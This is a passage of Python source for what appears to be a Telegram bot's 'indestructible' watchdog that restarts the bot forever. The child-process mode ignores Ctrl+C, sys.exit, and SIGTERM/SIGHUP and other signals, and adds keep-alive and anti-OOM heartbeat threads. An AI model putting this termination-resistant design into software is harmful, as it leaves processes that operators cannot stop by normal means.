      a "give up" — the bot still restarts.
    - Conflict: 2s wait then instant retake (Telegram requires this gap)
    - Network: instant retry, no penalty
    - This function itself is wrapped in a while True that catches
      BaseException — so even if something goes wrong in the watchdog
      logic itself, it NEVER exits
    """
    import traceback as _tb, time as _t

    _CPU_GUARD_SECS  = 0.5   # only applied when run_duration < 1s
    _CONFLICT_WAIT   = 2     # seconds to wait after Telegram conflict

    fail_count      = 0
    conflict_count  = 0
    total_restarts  = 0
    last_start_time = 0.0

    print("🔁 [WATCHDOG] ZERO-SLEEP INDESTRUCTIBLE — running forever.")

    # Outer loop — even if inner logic crashes, we keep going
    while True:
        try:
            total_restarts += 1
            now             = _t.time()
            run_duration    = now - last_start_time if last_start_time else 999
            last_start_time = now

            print(
                f"🔁 [WATCHDOG] Launch #{total_restarts} "
                f"run={run_duration:.1f}s fails={fail_count} conflicts={conflict_count}"
            )

            try:
                # Always fresh event loop — no stale state
                loop = asyncio.new_event_loop()
                asyncio.set_event_loop(loop)
                try:
                    loop.run_until_complete(main())
                finally:
                    # Clean up loop — errors here are harmless
                    try:
                        pending = asyncio.all_tasks(loop)
                        if pending:
                            loop.run_until_complete(
                                asyncio.gather(*pending, return_exceptions=True))
                    except Exception:
                        pass
                    try:
                        loop.close()
                    except Exception:
                        pass
                    asyncio.set_event_loop(None)

                # main() returned cleanly without exception
                print("⚠️  [WATCHDOG] main() clean exit — restarting...")
                if run_duration < 1:
                    _t.sleep(_CPU_GUARD_SECS)

            except KeyboardInterrupt:
                if _IS_CHILD_PROCESS:
                    # Child ignores Ctrl+C — always restarts
                    print("⚠️  [WATCHDOG-CHILD] KeyboardInterrupt ignored — restarting...")
                    if run_duration < 1:
                        _t.sleep(_CPU_GUARD_SECS)
                else:
                    print("🛑 [WATCHDOG] Ctrl+C — stopping.")
                    return  # Only intentional stop in parent

            except SystemExit as e:
                if e.code == 0 and not _IS_CHILD_PROCESS:
                    print("🛑 [WATCHDOG] sys.exit(0) in parent — stopping.")
                    return
                # Child never stops. Non-zero = crash = restart instantly
                fail_count += 1
                print(f"🔄 [WATCHDOG] SystemExit({e.code}) — restarting...")
                if run_duration < 1:
                    _t.sleep(_CPU_GUARD_SECS)

            except RuntimeError as e:
                if "CONFLICT_RESTART" in str(e):
                    conflict_count += 1
                    print(f"🔄 [WATCHDOG] Conflict #{conflict_count} — retaking in {_CONFLICT_WAIT}s...")
                    _t.sleep(_CONFLICT_WAIT)
                    conflict_count = max(0, conflict_count - 1)
                else:
                    fail_count += 1
                    print(f"💥 [WATCHDOG] RuntimeError: {type(e).__name__}: {e}")
                    _tb.print_exc()
                    if run_duration < 1:
                        _t.sleep(_CPU_GUARD_SECS)

            except BaseException as e:
                err = str(e).lower()

                # Telegram conflict as raw exception
                if "conflict" in err or "terminated by other getupdates" in err:
                    conflict_count += 1
                    print(f"⚠️  [WATCHDOG] Conflict(raw) #{conflict_count} — retaking in {_CONFLICT_WAIT}s...")
                    _t.sleep(_CONFLICT_WAIT)
                    conflict_count = max(0, conflict_count - 1)

                # Network errors — instant retry, no fail penalty
                elif any(x in err for x in (
                    "network", "timeout", "timed out", "connection",
                    "ssl", "httpx", "read", "eof", "broken pipe",
                    "remote end closed", "connection reset", "nodename nor",
                    "name or service not known", "temporary failure",
                )):
                    print(f"🌐 [WATCHDOG] Network({type(e).__name__}) — instant retry...")
                    # No sleep at all for network errors

                else:
                    # Any other crash — instant restart
                    fail_count += 1
                    print(f"💥 [WATCHDOG] Crash #{fail_count} {type(e).__name__}: {e}")
                    _tb.print_exc()
                    if run_duration < 1:
                        _t.sleep(_CPU_GUARD_SECS)

                # Reset fail counter every 20 so we never accumulate
                if fail_count >= 20:
                    print("🔄 [WATCHDOG] Resetting fail counter...")
                    fail_count = 0

        except Exception as _outer:
            # Watchdog outer loop crashed — this should never happen
            # but if it does, we keep going
            print(f"⚠️  [WATCHDOG-OUTER] Unexpected: {_outer} — continuing loop")
            try:
                _t.sleep(0.5)
            except Exception:
                pass

if __name__ == "__main__":

    # ── CHILD PROCESS MODE (launched by /selfhost start) ──────────────────────
    if _IS_CHILD_PROCESS:
        print("╔══════════════════════════════════════════╗")
        print("║  🔁  SELF-HOSTED CHILD — FOREVER 24/7    ║")
        print(f"║  PID={os.getpid()}  PPID={os.getppid()}")
        print("║  ZERO sleep. ZERO crash. INFINITE host.  ║")
        print("╚══════════════════════════════════════════╝")

        # Block ALL signals that could kill the process
        # Only os._exit() from bot-alive-checker can stop us
        for _sig in (signal.SIGHUP, signal.SIGTERM, signal.SIGPIPE,
                     signal.SIGUSR1, signal.SIGUSR2):
            try:
                signal.signal(_sig, signal.SIG_IGN)
            except Exception:
                pass

        # Keep-alive HTTP server
        try:
            _start_keep_alive_server()
        except Exception as _e:
            print(f"⚠️  [CHILD] keep-alive server skipped: {_e}")

        # Heartbeat — prevents Android/Linux OOM kill on idle
        try:
            _start_selfhost_heartbeat()
        except Exception as _e:
            print(f"⚠️  [CHILD] heartbeat skipped: {_e}")

        # Bot-alive checker — forces watchdog restart if Telegram stops responding
        try:
            _start_bot_alive_checker()
        except Exception as _e:
            print(f"⚠️  [CHILD] bot-alive checker skipped: {_e}")

        # Run indestructible watchdog FOREVER in an outer safety loop
        # If _watchdog_run() itself somehow exits, we restart it too
        while True:
            try:
                _watchdog_run()
            except KeyboardInterrupt:
                # Child ignores Ctrl+C — restart watchdog
                print("⚠️  [CHILD] KeyboardInterrupt in watchdog — restarting watchdog...")
                time.sleep(0.5)
            except Exception as _we:
                print(f"💥 [CHILD] watchdog exception: {_we} — restarting watchdog...")
                time.sleep(0.5)
            except SystemExit:
                # Only os._exit() from bot-alive-checker is intended
                # sys.exit() inside watchdog = restart watchdog
                print("⚠️  [CHILD] SystemExit in watchdog — restarting watchdog...")
                time.sleep(0.5)
        # Should never reach here — but just in case
        os._exit(1)

    # ── PARENT / NORMAL MODE ──────────────────────────────────────────────────
    _cloud_envs = ['RAILWAY_ENVIRONMENT', 'RENDER', 'HEROKU_APP_NAME',
                   'KOYEB_APP', 'FLY_APP_NAME', 'REPL_SLUG']
    _is_cloud = any(os.environ.get(e) for e in _cloud_envs) or os.environ.get('PORT')
    if _is_cloud:
        try:
            _start_keep_alive_server()
        except Exception:
            pass

    print("╔══════════════════════════════════════════╗")
    print("║  🔁  24/7 INDESTRUCTIBLE WATCHDOG        ║")
    print("║  /selfhost start → forever background    ║")
    print("║  Ctrl+C → stop                           ║")
    print("╚══════════════════════════════════════════╝")
    _watchdog_run()

